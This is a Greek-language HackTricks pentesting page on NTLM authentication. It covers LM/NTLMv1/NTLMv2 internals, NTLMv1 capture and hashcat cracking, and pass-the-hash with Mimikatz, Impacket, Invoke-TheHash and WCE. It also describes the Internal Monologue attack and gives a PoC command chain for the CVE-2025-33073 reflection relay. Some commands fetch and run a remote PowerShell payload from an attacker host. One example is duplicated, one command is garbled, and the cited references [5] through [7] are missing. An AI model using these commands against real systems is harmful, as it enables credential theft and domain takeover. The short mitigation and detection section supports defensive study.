# NTLM

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>Βασικές πληροφορίες

Σε περιβάλλοντα όπου χρησιμοποιούνται τα **Windows XP και Server 2003** , αξιοποιούνται κατακερματισμοί LM (Lan Manager), αν και είναι ευρέως γνωστό ότι μπορούν να παραβιαστούν εύκολα. Ένας συγκεκριμένος κατακερματισμός LM, `AAD3B435B51404EEAAD3B435B51404EE`, υποδεικνύει ότι δεν χρησιμοποιείται το LM και αντιστοιχεί στον κατακερματισμό μιας κενής συμβολοσειράς.

Από προεπιλογή, το πρωτόκολλο ελέγχου ταυτότητας **Kerberos** είναι η κύρια μέθοδος που χρησιμοποιείται. Το NTLM (NT LAN Manager) χρησιμοποιείται σε συγκεκριμένες περιπτώσεις: όταν δεν υπάρχει Active Directory ή τομέας, όταν το Kerberos δεν λειτουργεί λόγω εσφαλμένης ρύθμισης ή όταν επιχειρείται σύνδεση με διεύθυνση IP αντί για έγκυρο όνομα κεντρικού υπολογιστή.

Η παρουσία της κεφαλίδας **"NTLMSSP"** στα πακέτα δικτύου υποδεικνύει διαδικασία ελέγχου ταυτότητας NTLM.

Η υποστήριξη των πρωτοκόλλων ελέγχου ταυτότητας LM, NTLMv1 και NTLMv2 παρέχεται από ένα συγκεκριμένο DLL στη θέση `%windir%\Windows\System32\msv1\_0.dll`.

**Βασικά σημεία**:

- Οι κατακερματισμοί LM είναι ευάλωτοι, ενώ ένας κενός κατακερματισμός LM (`AAD3B435B51404EEAAD3B435B51404EE`) σημαίνει ότι δεν χρησιμοποιείται.
- Το Kerberos είναι η προεπιλεγμένη μέθοδος ελέγχου ταυτότητας, ενώ το NTLM χρησιμοποιείται μόνο υπό ορισμένες συνθήκες.
- Τα πακέτα ελέγχου ταυτότητας NTLM αναγνωρίζονται από την κεφαλίδα "NTLMSSP".
- Τα πρωτόκολλα LM, NTLMv1 και NTLMv2 υποστηρίζονται από το αρχείο συστήματος `msv1\_0.dll`.

## <span class="translation-source-anchor" id="lm-ntlmv1-and-ntlmv2"></span>LM, NTLMv1 και NTLMv2

Μπορείτε να ελέγξετε και να ρυθμίσετε ποιο πρωτόκολλο θα χρησιμοποιείται:

### <span class="translation-source-anchor" id="gui"></span>Γραφικό περιβάλλον χρήστη

Εκτελέστε το _secpol.msc_ -> Τοπικές πολιτικές -> Επιλογές ασφαλείας -> Ασφάλεια δικτύου: Επίπεδο ελέγχου ταυτότητας LAN Manager. Υπάρχουν 6 επίπεδα (από 0 έως 5).

![LM, NTLMv1 και NTLMv2 - Γραφικό περιβάλλον χρήστη: Εκτελέστε το secpol.msc - Τοπικές πολιτικές - Επιλογές ασφαλείας - Ασφάλεια δικτύου: Επίπεδο ελέγχου ταυτότητας LAN Manager. Υπάρχουν 6 επίπεδα (από 0 έως 5)](<../../images/image (919).png>)

### <span class="translation-source-anchor" id="registry"></span>Μητρώο

Αυτό θα ορίσει το επίπεδο 5:

```
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa\ /v lmcompatibilitylevel /t REG_DWORD /d 5 /f
```

Πιθανές τιμές:

```
0 - Send LM & NTLM responses
1 - Send LM & NTLM responses, use NTLMv2 session security if negotiated
2 - Send NTLM response only
3 - Send NTLMv2 response only
4 - Send NTLMv2 response only, refuse LM
5 - Send NTLMv2 response only, refuse LM & NTLM
```

## <span class="translation-source-anchor" id="basic-ntlm-domain-authentication-scheme"></span>Βασικό σχήμα ελέγχου ταυτότητας τομέα NTLM

1. Ο **χρήστης** εισάγει τα **διαπιστευτήριά** του
2. Ο υπολογιστής-πελάτης **στέλνει ένα αίτημα ελέγχου ταυτότητας** , διαβιβάζοντας το **όνομα τομέα** και το **όνομα χρήστη**
3. Ο **διακομιστής** στέλνει την **πρόκληση**
4. Ο **πελάτης κρυπτογραφεί** την **πρόκληση** χρησιμοποιώντας ως κλειδί το hash του κωδικού πρόσβασης και τη στέλνει ως απάντηση
5. Ο **διακομιστής στέλνει** στον **ελεγκτή τομέα** το **όνομα τομέα, το όνομα χρήστη, την πρόκληση και την απάντηση**. Αν **δεν** έχει ρυθμιστεί το Active Directory ή αν το όνομα τομέα είναι το όνομα του διακομιστή, τα διαπιστευτήρια **ελέγχονται τοπικά**.
6. Ο **ελεγκτής τομέα ελέγχει αν όλα είναι σωστά** και στέλνει τις πληροφορίες στον διακομιστή

Ο **διακομιστής** και ο **ελεγκτής τομέα** μπορούν να δημιουργήσουν ένα **ασφαλές κανάλι** μέσω του διακομιστή **Netlogon** , καθώς ο ελεγκτής τομέα γνωρίζει τον κωδικό πρόσβασης του διακομιστή (βρίσκεται στη βάση δεδομένων **NTDS.DIT** ).

### <span class="translation-source-anchor" id="local-ntlm-authentication-scheme"></span>Σχήμα τοπικής πιστοποίησης NTLM

Η πιστοποίηση είναι ίδια με αυτή που αναφέρθηκε **προηγουμένως, αλλά** ο **διακομιστής** γνωρίζει το **hash του χρήστη** που επιχειρεί να πιστοποιηθεί, μέσα στο αρχείο **SAM** . Έτσι, αντί να ρωτήσει τον ελεγκτή τομέα, ο **διακομιστής θα ελέγξει ο ίδιος** αν ο χρήστης μπορεί να πιστοποιηθεί.

### <span class="translation-source-anchor" id="ntlmv1-challenge"></span>Πρόκληση NTLMv1

Το **μήκος της πρόκλησης είναι 8 byte** και η **απάντηση έχει μήκος 24 byte** .

Το **NT hash (16 byte)** διαιρείται σε **3 μέρη των 7 byte το καθένα** (7B + 7B + (2B+0x00\*5)): το **τελευταίο μέρος συμπληρώνεται με μηδενικά**. Στη συνέχεια, η **πρόκληση** **κρυπτογραφείται ξεχωριστά** με κάθε μέρος και τα **κρυπτογραφημένα** byte που προκύπτουν **συνενώνονται**. Σύνολο: 8B + 8B + 8B = 24Bytes.

**Προβλήματα**:

- Έλλειψη **τυχαιότητας**
- Τα 3 μέρη μπορούν να **δεχτούν επίθεση ξεχωριστά** για την εύρεση του NT hash
- Το **DES μπορεί να παραβιαστεί**
- Το 3ο κλειδί αποτελείται πάντα από **5 μηδενικά**.
- Με την **ίδια πρόκληση** , η **απάντηση** θα είναι **ίδια**. Έτσι, μπορείτε να δώσετε στο θύμα ως **πρόκληση** τη συμβολοσειρά «**1122334455667788**» και να επιτεθείτε στην απάντηση χρησιμοποιώντας **προϋπολογισμένους πίνακες rainbow**.

### <span class="translation-source-anchor" id="ntlmv1-attack"></span>Επίθεση NTLMv1

Η μη περιορισμένη ανάθεση είναι λιγότερο συνηθισμένη στα σύγχρονα περιβάλλοντα, αλλά μια προσβάσιμη **υπηρεσία Print Spooler** μπορεί ακόμη να γίνει αντικείμενο κατάχρησης, ώστε να εξαναγκαστεί η πιστοποίηση σε έναν τέτοιο κεντρικό υπολογιστή.

Θα μπορούσατε να εκμεταλλευτείτε ορισμένα διαπιστευτήρια/συνεδρίες που έχετε ήδη στο AD, για να **ζητήσετε από τον εκτυπωτή να πιστοποιηθεί** σε κάποιον **κεντρικό υπολογιστή υπό τον έλεγχό σας**. Στη συνέχεια, χρησιμοποιώντας το `metasploit auxiliary/server/capture/smb` ή το `responder`, μπορείτε να **ορίσετε την πρόκληση πιστοποίησης σε 1122334455667788**, να καταγράψετε την προσπάθεια πιστοποίησης και, αν έγινε με **NTLMv1** , θα μπορέσετε να **την αποκρυπτογραφήσετε**.\
Αν χρησιμοποιείτε το `responder`, μπορείτε να δοκιμάσετε να **χρησιμοποιήσετε τη σημαία `--lm`** για να δοκιμάσετε να **υποβαθμίσετε** τον **έλεγχο ταυτότητας**.\
_Σημειώστε ότι για αυτήν την τεχνική ο έλεγχος ταυτότητας πρέπει να πραγματοποιηθεί με χρήση NTLMv1 (το NTLMv2 δεν είναι έγκυρο)._

Να θυμάστε ότι ο εκτυπωτής θα χρησιμοποιήσει τον λογαριασμό υπολογιστή κατά τον έλεγχο ταυτότητας και οι λογαριασμοί υπολογιστών χρησιμοποιούν **μεγάλους και τυχαίους κωδικούς πρόσβασης** , τους οποίους **πιθανότατα δεν θα μπορέσετε να σπάσετε** χρησιμοποιώντας συνήθη **λεξικά**. Όμως, ο έλεγχος ταυτότητας **NTLMv1** **χρησιμοποιεί DES** ([περισσότερες πληροφορίες εδώ](#ntlmv1-challenge)), οπότε, χρησιμοποιώντας υπηρεσίες ειδικά σχεδιασμένες για το σπάσιμο του DES, θα μπορέσετε να το σπάσετε (για παράδειγμα, μπορείτε να χρησιμοποιήσετε τις [https://crack.sh/](https://crack.sh) ή [https://ntlmv1.com/](https://ntlmv1.com)).

### <span class="translation-source-anchor" id="ntlmv1-attack-with-hashcat"></span>Επίθεση NTLMv1 με το hashcat

Το NTLMv1 μπορεί επίσης να δεχτεί επίθεση με το [NTLMv1 Multi Tool](https://github.com/evilmog/ntlmv1-multi), το οποίο μετατρέπει τα καταγεγραμμένα μηνύματα NTLMv1 σε μορφές κατάλληλες για το Hashcat.<sup>[[1]](#references)</sup>

Η εντολή

```bash
python3 ntlmv1.py --ntlmv1 hashcat::DUSTIN-5AA37877:76365E2D142B5612980C67D057EB9EFEEE5EF6EB6FF6E04D:727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595:1122334455667788
```

θα εμφάνιζε το παρακάτω:

```bash
['hashcat', '', 'DUSTIN-5AA37877', '76365E2D142B5612980C67D057EB9EFEEE5EF6EB6FF6E04D', '727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595', '1122334455667788']

Hostname: DUSTIN-5AA37877
Username: hashcat
Challenge: 1122334455667788
LM Response: 76365E2D142B5612980C67D057EB9EFEEE5EF6EB6FF6E04D
NT Response: 727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595
CT1: 727B4E35F947129E
CT2: A52B9CDEDAE86934
CT3: BB23EF89F50FC595

To Calculate final 4 characters of NTLM hash use:
./ct3_to_ntlm.bin BB23EF89F50FC595 1122334455667788

To crack with hashcat create a file with the following contents:
727B4E35F947129E:1122334455667788
A52B9CDEDAE86934:1122334455667788

To crack with hashcat:
./hashcat -m 14000 -a 3 -1 charsets/DES_full.charset --hex-charset hashes.txt ?1?1?1?1?1?1?1?1

To Crack with crack.sh use the following token
NTHASH:727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595
```

Δημιουργήστε ένα αρχείο με το εξής περιεχόμενο:

```bash
727B4E35F947129E:1122334455667788
A52B9CDEDAE86934:1122334455667788
```

Εκτελέστε το hashcat (κατά προτίμηση κατανεμημένα μέσω ενός εργαλείου όπως το hashtopolis), καθώς διαφορετικά θα χρειαστούν αρκετές ημέρες.

```bash
./hashcat -m 14000 -a 3 -1 charsets/DES_full.charset --hex-charset hashes.txt ?1?1?1?1?1?1?1?1
```

Σε αυτήν την περίπτωση γνωρίζουμε ότι ο κωδικός πρόσβασης είναι password, οπότε θα παρακάμψουμε τη διαδικασία για τις ανάγκες της επίδειξης:

```bash
python ntlm-to-des.py --ntlm b4b9b02e6f09a9bd760f388b67351e2b
DESKEY1: b55d6d04e67926
DESKEY2: bcba83e6895b9d

echo b55d6d04e67926>>des.cand
echo bcba83e6895b9d>>des.cand
```

Τώρα πρέπει να χρησιμοποιήσουμε τα hashcat-utilities για να μετατρέψουμε τα κλειδιά DES που ανακτήθηκαν στα επιμέρους τμήματα του κατακερματισμού NTLM:

```bash
./hashcat-utils/src/deskey_to_ntlm.pl b55d6d05e7792753
b4b9b02e6f09a9 # this is part 1

./hashcat-utils/src/deskey_to_ntlm.pl bcba83e6895b9d
bd760f388b6700 # this is part 2
```

Τέλος, το τελευταίο μέρος:

```bash
./hashcat-utils/src/ct3_to_ntlm.bin BB23EF89F50FC595 1122334455667788

586c # this is the last part
```

Συνδυάστε τα:

```bash
NTHASH=b4b9b02e6f09a9bd760f388b6700586c
```

### <span class="translation-source-anchor" id="ntlmv2-challenge"></span>Πρόκληση NTLMv2

**Το μήκος της πρόκλησης είναι 8 byte** και **αποστέλλονται 2 αποκρίσεις**: Η μία έχει μήκος **24 byte** , ενώ το μήκος της **άλλης** είναι **μεταβλητό**.

**Η πρώτη απόκριση** δημιουργείται κρυπτογραφώντας με **HMAC_MD5** τη **συμβολοσειρά** που αποτελείται από τον **πελάτη και τον τομέα** και χρησιμοποιώντας ως **κλειδί** τον **κατακερματισμό MD4** του **κατακερματισμού NT**. Στη συνέχεια, το **αποτέλεσμα** θα χρησιμοποιηθεί ως **κλειδί** για την κρυπτογράφηση της **πρόκλησης** με **HMAC_MD5** . Σε αυτό **θα προστεθεί μια πρόκληση πελάτη 8 byte**. Σύνολο: 24 B.

**Η δεύτερη απόκριση** δημιουργείται με τη χρήση **πολλών τιμών** (μιας νέας πρόκλησης πελάτη, μιας **χρονοσφραγίδας** για την αποτροπή **επιθέσεων επανάληψης**...)

Αν έχετε ένα **PCAP που περιέχει επιτυχημένη ανταλλαγή ελέγχου ταυτότητας**, εξαγάγετε τον τομέα, το όνομα χρήστη, την πρόκληση του διακομιστή και την απόκριση NTLMv2, μορφοποιήστε την καταγραφή για το Hashcat και χρησιμοποιήστε τη λειτουργία `5600` για να επιχειρήσετε την ανάκτηση του κωδικού πρόσβασης. Ο αρχειοθετημένος πρακτικός οδηγός διατηρεί τη διαδικασία εξαγωγής πεδίων πακέτων, ενώ τα παραδείγματα του Hashcat καθορίζουν την τρέχουσα αποδεκτή μορφή.<sup>[[2]](#references)[[7]](#references)</sup>

## <span class="translation-source-anchor" id="pass-the-hash"></span>Μεταβίβαση κατακερματισμού

**Μόλις αποκτήσετε το hash του θύματος**, μπορείτε να το χρησιμοποιήσετε για να το **παριστάνετε** .\
Πρέπει να χρησιμοποιήσετε ένα **εργαλείο** που θα **εκτελέσει** τον **έλεγχο ταυτότητας NTLM χρησιμοποιώντας** αυτό το **hash**, **ή** μπορείτε να δημιουργήσετε ένα νέο **sessionlogon** και να **εισαγάγετε** αυτό το **hash** μέσα στο **LSASS**, ώστε κάθε φορά που **εκτελείται έλεγχος ταυτότητας NTLM**, να **χρησιμοποιείται αυτό το hash.** Αυτό κάνει η mimikatz.

**Παρακαλούμε, να θυμάστε ότι μπορείτε να πραγματοποιήσετε επιθέσεις Pass-the-Hash και χρησιμοποιώντας λογαριασμούς υπολογιστών.**

### **Mimikatz**

**Πρέπει να εκτελείται ως διαχειριστής**

```bash
Invoke-Mimikatz -Command '"sekurlsa::pth /user:username /domain:domain.tld /ntlm:NTLMhash /run:powershell.exe"'
```

Αυτό εκκινεί μια διεργασία με τον τρέχοντα τοπικό χρήστη, ενώ το LSASS συσχετίζει τα παρεχόμενα διαπιστευτήρια με τη σύνδεσή του για εξερχόμενη πρόσβαση στο δίκτυο. Στη συνέχεια, μπορείτε να αποκτήσετε πρόσβαση σε πόρους δικτύου ως ο παρεχόμενος χρήστης, όπως και με το `runas /netonly`, χωρίς να γνωρίζετε τον κωδικό πρόσβασης σε απλό κείμενο.

### <span class="translation-source-anchor" id="pass-the-hash-from-linux"></span>Pass-the-Hash από Linux

Μπορείτε να αποκτήσετε εκτέλεση κώδικα σε μηχανήματα Windows χρησιμοποιώντας Pass-the-Hash από Linux.\
[**Δείτε πρακτικά παραδείγματα εκτέλεσης Pass-the-Hash με το Impacket PsExec.**](../lateral-movement/psexec-and-winexec.md#impacket-psexecpy-psexec-like)

### <span class="translation-source-anchor" id="impacket-windows-compiled-tools"></span>Μεταγλωττισμένα εργαλεία του Impacket για Windows

Μπορείτε να κατεβάσετε[ εδώ τα δυαδικά αρχεία του impacket για Windows](https://github.com/ropnop/impacket_static_binaries/releases/tag/0.9.21-dev-binaries).

- **psexec_windows.exe** `C:\AD\MyTools\psexec_windows.exe -hashes ":b38ff50264b74508085d82c69794a4d8" svcadmin@dcorp-mgmt.my.domain.local`
- **wmiexec.exe** `wmiexec_windows.exe -hashes ":b38ff50264b74508085d82c69794a4d8" svcadmin@dcorp-mgmt.dollarcorp.moneycorp.local`
- **atexec.exe** (Σε αυτήν την περίπτωση πρέπει να καθορίσετε μια εντολή· τα cmd.exe και powershell.exe δεν είναι έγκυρα για την απόκτηση διαδραστικού κελύφους)`C:\AD\MyTools\atexec_windows.exe -hashes ":b38ff50264b74508085d82c69794a4d8" svcadmin@dcorp-mgmt.dollarcorp.moneycorp.local 'whoami'`
- Υπάρχουν αρκετά ακόμη δυαδικά αρχεία του Impacket...

### Invoke-TheHash

Μπορείτε να λάβετε τα σενάρια PowerShell από εδώ: [https://github.com/Kevin-Robertson/Invoke-TheHash](https://github.com/Kevin-Robertson/Invoke-TheHash)<sup>[[3]](#references)</sup>

#### Invoke-SMBExec

```bash
Invoke-SMBExec -Target dcorp-mgmt.my.domain.local -Domain my.domain.local -Username username -Hash b38ff50264b74508085d82c69794a4d8 -Command 'powershell -ep bypass -Command "iex(iwr http://172.16.100.114:8080/pc.ps1 -UseBasicParsing)"' -verbose
```

#### Invoke-WMIExec

```bash
Invoke-SMBExec -Target dcorp-mgmt.my.domain.local -Domain my.domain.local -Username username -Hash b38ff50264b74508085d82c69794a4d8 -Command 'powershell -ep bypass -Command "iex(iwr http://172.16.100.114:8080/pc.ps1 -UseBasicParsing)"' -verbose
```

#### Invoke-SMBClient

```bash
Invoke-SMBClient -Domain dollarcorp.moneycorp.local -Username svcadmin -Hash b38ff50264b74508085d82c69794a4d8 [-Action Recurse] -Source \\dcorp-mgmt.my.domain.local\C$\ -verbose
```

#### Invoke-SMBEnum

```bash
Invoke-SMBEnum -Domain dollarcorp.moneycorp.local -Username svcadmin -Hash b38ff50264b74508085d82c69794a4d8 -Target dcorp-mgmt.dollarcorp.moneycorp.local -verbose
```

#### Invoke-TheHash

Αυτή η συνάρτηση συνδυάζει τις προηγούμενες λειτουργίες. Μπορείτε να καθορίσετε **πολλούς κεντρικούς υπολογιστές**, να εξαιρέσετε επιλεγμένους στόχους και να επιλέξετε _SMBExec, WMIExec, SMBClient,_ ή _SMBEnum_. Αν επιλέξετε **SMBExec** ή **WMIExec** χωρίς παράμετρο _**Command**_ , απλώς ελέγχει αν έχετε επαρκή δικαιώματα.

```
Invoke-TheHash -Type WMIExec -Target 192.168.100.0/24 -TargetExclude 192.168.100.50 -Username Administ -ty    h F6F38B793DB6A94BA04A52F1D3EE92F0
```

### <span class="translation-source-anchor" id="evil-winrm-pass-the-hash"></span>[Evil-WinRM: χρήση hash αντί κωδικού πρόσβασης](../../network-services-pentesting/5985-5986-pentesting-winrm.md#using-evil-winrm)

### <span class="translation-source-anchor" id="windows-credentials-editor-wce"></span>Επεξεργαστής διαπιστευτηρίων των Windows (WCE)

**Πρέπει να εκτελεστεί ως διαχειριστής**

Αυτό το εργαλείο κάνει το ίδιο πράγμα με το mimikatz (τροποποιεί τη μνήμη LSASS).

```
wce.exe -s <username>:<domain>:<hash_lm>:<hash_nt>
```

### <span class="translation-source-anchor" id="manual-windows-remote-execution-with-username-and-password"></span>Μη αυτόματη απομακρυσμένη εκτέλεση στα Windows με όνομα χρήστη και κωδικό πρόσβασης


{{#ref}}
../lateral-movement/
{{#endref}}

## <span class="translation-source-anchor" id="extracting-credentials-from-a-windows-host"></span>Εξαγωγή διαπιστευτηρίων από έναν κεντρικό υπολογιστή Windows

Για περισσότερες πληροφορίες, δείτε την ενότητα [**Κλοπή διαπιστευτηρίων των Windows**](../stealing-credentials/README.md).

## <span class="translation-source-anchor" id="internal-monologue-attack"></span>Επίθεση Internal Monologue

Η επίθεση Internal Monologue είναι μια αθέατη τεχνική εξαγωγής διαπιστευτηρίων που επιτρέπει σε έναν εισβολέα να ανακτήσει κατακερματισμούς NTLM από το μηχάνημα ενός θύματος **χωρίς να αλληλεπιδρά άμεσα με τη διεργασία LSASS**. Σε αντίθεση με το Mimikatz, το οποίο διαβάζει κατακερματισμούς απευθείας από τη μνήμη και συχνά αποκλείεται από λύσεις ασφάλειας τελικών σημείων ή το Credential Guard, αυτή η επίθεση αξιοποιεί **τοπικές κλήσεις στο πακέτο ελέγχου ταυτότητας NTLM (MSV1_0) μέσω της διεπαφής SSPI (Security Support Provider Interface)**. Ο εισβολέας αρχικά **υποβαθμίζει τις ρυθμίσεις NTLM** (π.χ. LMCompatibilityLevel, NTLMMinClientSec, RestrictSendingNTLMTraffic), ώστε να επιτρέπεται το NetNTLMv1. Στη συνέχεια, πλαστοπροσωπεί υπάρχοντα διακριτικά χρηστών που αποκτήθηκαν από εκτελούμενες διεργασίες και ενεργοποιεί τοπικά τον έλεγχο ταυτότητας NTLM, για να δημιουργήσει αποκρίσεις NetNTLMv1 χρησιμοποιώντας μια γνωστή πρόκληση.<sup>[[4]](#references)</sup>

Αφού καταγράψει αυτές τις αποκρίσεις NetNTLMv1, ο εισβολέας μπορεί να ανακτήσει γρήγορα τους αρχικούς κατακερματισμούς NTLM χρησιμοποιώντας **προϋπολογισμένους πίνακες rainbow**, διευκολύνοντας περαιτέρω επιθέσεις Pass-the-Hash για πλευρική μετακίνηση. Είναι σημαντικό ότι η επίθεση Internal Monologue παραμένει αθέατη, επειδή δεν δημιουργεί κίνηση δικτύου, δεν εισάγει κώδικα και δεν προκαλεί άμεσες αποτυπώσεις μνήμης, γεγονός που δυσκολεύει τον εντοπισμό της από τους αμυνόμενους σε σύγκριση με παραδοσιακές μεθόδους όπως το Mimikatz.

Αν το NetNTLMv1 δεν γίνεται αποδεκτό λόγω επιβεβλημένων πολιτικών ασφαλείας, ο εισβολέας ενδέχεται να μην καταφέρει να ανακτήσει απόκριση NetNTLMv1.

Για την αντιμετώπιση αυτής της περίπτωσης, το εργαλείο Internal Monologue ενημερώθηκε: αποκτά δυναμικά ένα διακριτικό διακομιστή χρησιμοποιώντας το `AcceptSecurityContext()`, ώστε να μπορεί και πάλι να **καταγράψει αποκρίσεις NetNTLMv2** αν αποτύχει το NetNTLMv1. Παρότι το NetNTLMv2 είναι πολύ δυσκολότερο να παραβιαστεί, εξακολουθεί να ανοίγει τον δρόμο για επιθέσεις αναμετάδοσης ή, σε περιορισμένες περιπτώσεις, για επιθέσεις ωμής βίας εκτός σύνδεσης.

Μπορείτε να βρείτε το PoC στο **[https://github.com/eladshamir/Internal-Monologue](https://github.com/eladshamir/Internal-Monologue)**.<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="ntlm-relay-and-responder"></span>Αναμετάδοση NTLM και Responder

**Διαβάστε εδώ έναν αναλυτικό οδηγό για την εκτέλεση αυτών των επιθέσεων:**


{{#ref}}
../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md
{{#endref}}

## <span class="translation-source-anchor" id="parse-ntlm-challenges-from-a-network-capture"></span>Ανάλυση προκλήσεων NTLM από καταγραφή δικτυακής κίνησης

**Μπορείτε να χρησιμοποιήσετε** [**https://github.com/mlgualtieri/NTLMRawUnHide**](https://github.com/mlgualtieri/NTLMRawUnHide)

## <span class="translation-source-anchor" id="ntlm--kerberos-reflection-via-serialized-spns-cve-2025-33073"></span>NTLM και Kerberos *ανακλάσεις* μέσω σειριοποιημένων SPN (CVE-2025-33073)

Τα Windows περιλαμβάνουν αρκετούς μηχανισμούς μετριασμού που επιχειρούν να αποτρέψουν επιθέσεις *ανάκλασης* , κατά τις οποίες ένας έλεγχος ταυτότητας NTLM (ή Kerberos) που προέρχεται από έναν κεντρικό υπολογιστή αναμεταδίδεται πίσω στον **ίδιο** κεντρικό υπολογιστή, ώστε να αποκτηθούν δικαιώματα SYSTEM.  

Η Microsoft διέκοψε τις περισσότερες γνωστές αλυσίδες με τα MS08-068 (SMB→SMB), MS09-013 (HTTP→SMB), MS15-076 (DCOM→DCOM) και μεταγενέστερες ενημερώσεις κώδικα, ωστόσο, το **CVE-2025-33073** δείχνει ότι οι προστασίες μπορούν ακόμη να παρακαμφθούν μέσω της κατάχρησης του τρόπου με τον οποίο ο **πελάτης SMB περικόπτει τα Service Principal Names (SPN)** που περιέχουν *marshalled* (σειριοποιημένες) πληροφορίες προορισμού.<sup>[[5]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="tldr-of-the-bug"></span>Συνοπτικά για το σφάλμα
1. Ένας εισβολέας καταχωρίζει μια **εγγραφή DNS A** της οποίας η ετικέτα κωδικοποιεί ένα marshalled SPN – π.χ.
   `srv11UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA → 10.10.10.50`
2. Το θύμα εξαναγκάζεται να πραγματοποιήσει έλεγχο ταυτότητας σε αυτό το όνομα κεντρικού υπολογιστή (PetitPotam, DFSCoerce κ.λπ.).
3. Όταν ο πελάτης SMB περνά τη συμβολοσειρά προορισμού `cifs/srv11UWhRCAAAAA…` στο `lsasrv!LsapCheckMarshalledTargetInfo`, η κλήση στο `CredUnmarshalTargetInfo` **αφαιρεί** το σειριοποιημένο blob, αφήνοντας το **`cifs/srv1`**.
4. Η `msv1_0!SspIsTargetLocalhost` (ή το αντίστοιχο στοιχείο του Kerberos) θεωρεί πλέον ότι ο προορισμός είναι *localhost* , επειδή το σύντομο τμήμα του ονόματος κεντρικού υπολογιστή αντιστοιχεί στο όνομα του υπολογιστή (`SRV1`).
5. Κατά συνέπεια, ο διακομιστής ορίζει το `NTLMSSP_NEGOTIATE_LOCAL_CALL` και εισάγει το **διακριτικό πρόσβασης SYSTEM του LSASS** στο περιβάλλον (για το Kerberos δημιουργείται ένα κλειδί υποσυνεδρίας με σήμανση SYSTEM).
6. Η αναμετάδοση αυτού του ελέγχου ταυτότητας με το `ntlmrelayx.py` **ή** το `krbrelayx.py` παρέχει πλήρη δικαιώματα SYSTEM στον ίδιο κεντρικό υπολογιστή.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="quick-poc"></span>Γρήγορο PoC
```bash
# Add malicious DNS record
dnstool.py -u 'DOMAIN\\user' -p 'pass' 10.10.10.1 \
          -a add -r srv11UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA \
          -d 10.10.10.50

# Trigger authentication
PetitPotam.py -u user -p pass -d DOMAIN \
             srv11UWhRCAAAAAAAAAAAAAAAAA… TARGET.DOMAIN.LOCAL

# Relay listener (NTLM)
ntlmrelayx.py -t TARGET.DOMAIN.LOCAL -smb2support

# Relay listener (Kerberos) – remove NTLM mechType first
krbrelayx.py -t TARGET.DOMAIN.LOCAL -smb2support
```

### <span class="translation-source-anchor" id="patch--mitigations"></span>Ενημέρωση κώδικα και μέτρα μετριασμού
* Η ενημέρωση κώδικα KB για το **CVE-2025-33073** προσθέτει έναν έλεγχο στο `mrxsmb.sys::SmbCeCreateSrvCall`, ο οποίος αποκλείει κάθε σύνδεση SMB της οποίας ο προορισμός περιέχει marshalled πληροφορίες (`CredUnmarshalTargetInfo` ≠ `STATUS_INVALID_PARAMETER`).<sup>[[5]](#references)[[6]](#references)</sup>
* Επιβάλετε την **υπογραφή SMB** στους προορισμούς αναμετάδοσης SMB. Για άλλους προορισμούς, αξιολογήστε τις απαιτήσεις υπογραφής ή Extended Protection του αντίστοιχου πρωτοκόλλου, καθώς και το επίπεδο ενημερώσεων κώδικα· η υπογραφή SMB από μόνη της δεν καθορίζει αν είναι δυνατή η αναμετάδοση HTTPS WinRM.
* Παρακολουθείτε εγγραφές DNS που μοιάζουν με `*<base64>...*` και αποκλείετε τους φορείς εξαναγκασμού (PetitPotam, DFSCoerce, AuthIP...).

### <span class="translation-source-anchor" id="detection-ideas"></span>Ιδέες για ανίχνευση
* Καταγραφές δικτύου με `NTLMSSP_NEGOTIATE_LOCAL_CALL`, όπου η IP του πελάτη ≠ η IP του διακομιστή.
* Μήνυμα Kerberos AP-REQ που περιέχει κλειδί υποσυνεδρίας και όνομα αρχής πελάτη ίδιο με το όνομα του κεντρικού υπολογιστή.
* Συνδέσεις SYSTEM στα συμβάντα Windows 4624/4648, ακολουθούμενες αμέσως από απομακρυσμένες εγγραφές SMB από τον ίδιο κεντρικό υπολογιστή.<sup>[[5]](#references)</sup>

Ένα όνομα DNS με σειριοποιημένες πληροφορίες προορισμού μπορεί επίσης να κατευθύνει τον εξαναγκασμένο έλεγχο ταυτότητας προς έναν εισβολέα, για **αναμετάδοση μεταξύ πρωτοκόλλων** σε ένα τελικό σημείο web enrollment του AD CS. Αυτό είναι διαφορετικό αποτέλεσμα από την ανακλαστική επίθεση στον ίδιο κεντρικό υπολογιστή: οι [προϋποθέσεις enrollment ESC8](../active-directory-methodology/ad-certificates/domain-escalation.md#ntlm-relay-to-ad-cs-http-endpoints--esc8), τα δικαιώματα εγγραφής DNS, μια διαδρομή εξαναγκασμού και το επίπεδο ενημερώσεων κώδικα του προορισμού πρέπει να αξιολογηθούν ανεξάρτητα.

Για την παραλλαγή τοπικής ανάκλασης του **Μαρτίου 2026** , η οποία καταχράται τις **αυθαίρετες θύρες SMB** και την **επαναχρησιμοποίηση σύνδεσης TCP** για να αποκτήσει πρόσβαση στο `NT AUTHORITY\SYSTEM`, δείτε:

{{#ref}}
../windows-local-privilege-escalation/local-ntlm-reflection-via-smb-arbitrary-port.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Πηγές
- [1] [evilmog/ntlmv1-multi – Εργαλείο πολλαπλών χρήσεων NTLMv1](https://github.com/evilmog/ntlmv1-multi)
- [2] [Παραδείγματα hash του Hashcat – NetNTLMv2 (λειτουργία 5600)](https://hashcat.net/wiki/doku.php?id=example_hashes)
- [3] [Kevin-Robertson/Invoke-TheHash – βοηθητικά εργαλεία PowerShell για Pass The Hash](https://github.com/Kevin-Robertson/Invoke-TheHash)
- [4] [Επίθεση Internal Monologue: ανάκτηση κατακερματισμών NTLM χωρίς πρόσβαση στο LSASS](https://github.com/eladshamir/Internal-Monologue)
